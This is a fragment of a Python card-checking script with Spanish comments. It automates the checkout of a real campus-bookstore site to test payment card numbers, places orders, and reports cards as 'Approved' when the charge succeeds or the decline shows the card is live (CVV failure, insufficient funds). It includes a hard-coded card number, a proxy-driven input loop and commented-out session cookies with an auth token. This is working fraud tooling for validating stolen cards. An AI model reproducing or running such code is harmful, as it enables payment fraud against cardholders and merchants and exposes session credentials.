                        return {
                            'status': 'error',
                            'reason': 'No se encontró addressId en la respuesta',
                            'response': request7.text[:500],  # muestra parte de la respuesta para debug
                        }
                    addressId = addressId_split[1].split('"')[0]


                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyNDc4OSUyQ0E5JTJGdnFnQ1RsNWVzWUdSeDg2cmI1cHprVWVVM3pxdFFGYTAwcldyJTJGMUNMZThkem1GdjFLc3BQbUgwSEJXc2d6eXk4eEtWNzZUMzZLQWtLSDJCTXBEdGRrY2cwbDI1UzJEczhFRGgxdGU3Uk41TUp1Q3Ftd0ZDJTJCY28lMkZtR21SZWRud1l4d29FUiUyRlY2ejRGeGZ6Y2o0eDIxWGVQd3NsNDBDQkFwekJvUWowN2VPTW5mZFBySUclMkZCdEhuYldpaUZuQjNUVmlUbGh1OThLTkJZWlE5QlgxMTJvNDRHOVFDdDZocHlaSEdWN29rcGFWV2xkJTJCbThHbmFydGd2UnZ0a3lLZUFibE5USXJhQ3NCV2Fub2NGb3dBNkElM0QlM0QiLCJXQ1RydXN0ZWRUb2tlbiI6IjEwMjMxMjQ3ODklMkNCMFo3N1olMkJQUDlFdm90UmNnUkZKOWExUm1jMjlqZEQ3SFNsR1E5JTJGM0FBayUzRCIsIkNvb2tpZSI6IldDX1BFUlNJU1RFTlQ9UlR4TTdnVSUyRkFyVU9DMHJ1OG95SGtYTlI2V0JYSk5ORSUyRjlKaCUyRmpQZnU3YyUzRCUzQjIwMjYtMDMtMjUrMjIlM0ExMCUzQTQyLjA4OV8xNzc0NDk0NjQyMDgyLTI3MzE3XzUzNjQwNV8xMDIzMTI0Nzg5JTJDLTElMkNVU0QlMkMyMDI2LTAzLTI1KzIyJTNBMTAlM0E0Mi4wODhfNTM2NDA1IiwicmVnaXN0ZXJUeXBlIjoiRyIsImlhdCI6MTc3NDQ5NDY0Mn0.FhTwXIVdxigDT5iLyHuDzIGI-uc3S81z2fWUItRhefU; efollett_rememberme=; _pxhd=BXWuCGHFAnkzOshBYnTb9ZqNLCVcXDtornZvdFOEI9xUN7835qtvM0jnQRpHuMLYRzVhxDZ28j8B4ypi9/PMWg==:NWCTDrJ/MZA9QiSuCw8etts6Ug4QjrNeesQHUlLhXB4INURcjSD7I/QqPW25/oUe8IBbT9hGdKRcpfxPwI5WF9Xp5Enu/gekUvRg161ouiY=',
                    }

                    params = {
                        'storeId': '10725',
                        'langId': '-1',
                    }

                    json_data = {
                        'pin': '111',
                        'account': accountpay,
                        'payMethodType': ccd['type'],
                        'paymentNumber': '0',
                        'code': '',
                        'authorizationProvider': '',
                        'redirectURI': '',
                        'billingAddressId': addressId,
                        'tokenType': 'LVT',
                        'cardExpiryMonth': ccd['mm'],
                        'cardExpiryYear': ccd['yy'],
                    }
                   

                    request8 = await session.post(
                        'https://svc.bkstr.com/checkout/applyPaymentMethod',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )
           

                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        # Already added when you pass json=
                        # 'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyNDc4OSUyQ0E5JTJGdnFnQ1RsNWVzWUdSeDg2cmI1cHprVWVVM3pxdFFGYTAwcldyJTJGMUNMZThkem1GdjFLc3BQbUgwSEJXc2d6eXk4eEtWNzZUMzZLQWtLSDJCTXBEdGRrY2cwbDI1UzJEczhFRGgxdGU3Uk41TUp1Q3Ftd0ZDJTJCY28lMkZtR21SZWRud1l4d29FUiUyRlY2ejRGeGZ6Y2o0eDIxWGVQd3NsNDBDQkFwekJvUWowN2VPTW5mZFBySUclMkZCdEhuYldpaUZuQjNUVmlUbGh1OThLTkJZWlE5QlgxMTJvNDRHOVFDdDZocHlaSEdWN29rcGFWV2xkJTJCbThHbmFydGd2UnZ0a3lLZUFibE5USXJhQ3NCV2Fub2NGb3dBNkElM0QlM0QiLCJXQ1RydXN0ZWRUb2tlbiI6IjEwMjMxMjQ3ODklMkNCMFo3N1olMkJQUDlFdm90UmNnUkZKOWExUm1jMjlqZEQ3SFNsR1E5JTJGM0FBayUzRCIsIkNvb2tpZSI6IldDX1BFUlNJU1RFTlQ9UlR4TTdnVSUyRkFyVU9DMHJ1OG95SGtYTlI2V0JYSk5ORSUyRjlKaCUyRmpQZnU3YyUzRCUzQjIwMjYtMDMtMjUrMjIlM0ExMCUzQTQyLjA4OV8xNzc0NDk0NjQyMDgyLTI3MzE3XzUzNjQwNV8xMDIzMTI0Nzg5JTJDLTElMkNVU0QlMkMyMDI2LTAzLTI1KzIyJTNBMTAlM0E0Mi4wODhfNTM2NDA1IiwicmVnaXN0ZXJUeXBlIjoiRyIsImlhdCI6MTc3NDQ5NDY0Mn0.FhTwXIVdxigDT5iLyHuDzIGI-uc3S81z2fWUItRhefU; efollett_rememberme=; _pxhd=Dwj38Au3IFY4i-TsfHlQL8xlWbhLMUgePu7zU8Ydkv2vz5HqABEroDoCiR20ViiubiPM-7RwoXyeD4chPFy2zw==:DaqRDwt2FRdh3FfameocDYHL8yZ7p1zOxmFWqyVbgcCOqQOVLUOagBsS6j4wjFS3kuBjMbhGUMAEmyPvsHbzndzzjJonFL4XzAVyB341qZw=',
                    }

                    params = {
                        'storeId': '10725',
                        'catalogId': '11077',
                        'langId': '-1',
                    }

                    json_data = {}

                    request9 = await session.post(
                        'https://svc.bkstr.com/order/placeorder',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )
    
                    if '"redirecturl":"OrderConfirmation"' in request9.text:
                        res2 = 'Approved ✅'
                        mensaje_final = 'Charged 7$'
                    else:
                        message = tools.find_between(request9.text, '"VantivErrorMessage":"', '"') 
                        code = tools.find_between(request9.text, '"VantivAuthResponse":"', '"') 
                        mensaje_final = f"{code} - {message}"


                        if 'CVV2/CID Fail' in message:
                            res2 = "Approved ✅"
                        elif 'Insufficient Funds' in message or 'Funds' in message:
                            res2 = "Approved ✅"
                        else:
                            res2 = "Declined ❌"

                    # ########### code end #############
                    res.update({"message": mensaje_final, "status": res2, "time": round(time.time() - start, 2), "ip": ip})
                    return res
            except Exception as e:
                print(f"Error en la linea {e.__traceback__.tb_lineno}: {str(e)}")
                continue
        return res

if __name__ == "__main__":
    print(asyncio.run(chk.code("4110905023659542|07|2029|423", None)))

#if __name__ == "__main__":
#    proxy = input("Proxy: ")
#    while True:
#        card = input("Enter Card: ")
#        print(asyncio.run(chk.code(card, proxy)))